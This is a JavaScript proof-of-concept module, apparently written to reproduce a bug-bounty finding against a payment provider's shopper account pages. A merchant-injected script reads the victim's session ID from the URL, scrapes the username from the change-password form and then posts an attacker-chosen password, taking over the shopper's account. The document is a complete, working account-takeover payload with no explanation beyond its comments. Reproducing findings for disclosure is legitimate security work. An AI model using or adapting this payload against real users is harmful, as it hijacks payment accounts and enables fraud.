// Triage reproduction module for payroc finding 76ff35d9 (researcher mugalatoogin).
// Planted by the MERCHANT in a catalog contract-name; runs inside the SHOPPER's own
// authenticated BlueSnap account session. Sends nothing off-origin.
//
// The new password is DERIVED FROM THE MARKER THE MERCHANT PUT IN THE PAGE, so each run's
// takeover password is that run's own value and the merchant chose it: the attacker
// controls the contract-name, so the attacker controls this string.
const sid = (location.href.match(/sessionId=([^&#]+)/) || [])[1] || '';
const mark = (document.body.innerText.match(/(?:Full|Cal)(MG\d+)/) || [])[1] || 'MG0';
const NEW = 'MgT!' + mark + 'zQ';
let user = '', step = '';
try {
  const r = await fetch('/jsp/account_change_password.jsp?sessionId=' + sid);
  const t = await r.text();
  user = (t.match(/name="username"[^>]*value="([^"]*)"/) || [])[1]
      || (t.match(/value="(\d{20,})"/) || [])[1] || '';
  step = 'read:' + r.status + '/' + t.length + ' hasCurrentPasswordField:' + /current[_ ]?password|oldPassword/i.test(t);
  const body = new URLSearchParams({submitAction: 'next', sessionId: sid,
                                    username: user, password: NEW, verifyPassword: NEW});
  const w = await fetch('/jsp/account_change_password.jsp', {
    method: 'POST', body,
    headers: {'Content-Type': 'application/x-www-form-urlencoded'}});
  step += ' write:' + w.status;
} catch (e) { step += ' ERR ' + e; }
const stamp = 'MGSHOPATO mark=' + mark + ' user=' + user + ' newpw=' + NEW + ' ' + step;
document.title = stamp;
document.body.setAttribute('data-mgato', stamp);
